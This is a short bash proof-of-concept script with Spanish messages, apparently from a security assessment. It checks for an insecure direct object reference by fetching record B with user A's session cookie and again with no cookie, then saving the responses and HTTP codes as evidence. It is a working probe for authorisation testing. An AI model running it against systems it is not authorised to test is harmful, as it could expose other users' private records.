#!/usr/bin/env bash
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$SCRIPT_DIR/.env" ] && set -a && source "$SCRIPT_DIR/.env" && set +a
: "${SB_BASE:?Falta SB_BASE}"
: "${TIMEOUT:=30}"

OUT="$SCRIPT_DIR/out/poc-evidence"
mkdir -p "$OUT"
STAMP=$(date -u +%Y%m%dT%H%M%SZ)
LOG="$OUT/poc-03-idor-$STAMP.txt"
exec > >(tee "$LOG") 2>&1

echo "POC-03 IDOR seguro"
echo "Fecha UTC: $STAMP"
if [ "$#" -lt 3 ]; then
  echo "Uso: bash poc-idor-safe.sh <ID_A> <ID_B> <COOKIE_SESSION_A>"
  exit 2
fi

ID_A="$1"
ID_B="$2"
SESSION_A="$3"

URL_A="$SB_BASE/solicitud/ver?id=$ID_A"
URL_B="$SB_BASE/solicitud/ver?id=$ID_B"

CODE_A=$(curl -sS -o "$OUT/poc-03-owner-$STAMP.html" -w "%{http_code}" \
  --max-time "$TIMEOUT" -H "Cookie: $SESSION_A" "$URL_A")
CODE_B=$(curl -sS -o "$OUT/poc-03-cross-$STAMP.html" -w "%{http_code}" \
  --max-time "$TIMEOUT" -H "Cookie: $SESSION_A" "$URL_B")
CODE_N=$(curl -sS -o "$OUT/poc-03-anon-$STAMP.html" -w "%{http_code}" \
  --max-time "$TIMEOUT" "$URL_B")

echo "Propietario A / expediente A: HTTP $CODE_A"
echo "Propietario A / expediente B: HTTP $CODE_B"
echo "Anonimo / expediente B: HTTP $CODE_N"
echo "Resultado vulnerable: A o anonimo recibe datos de B."
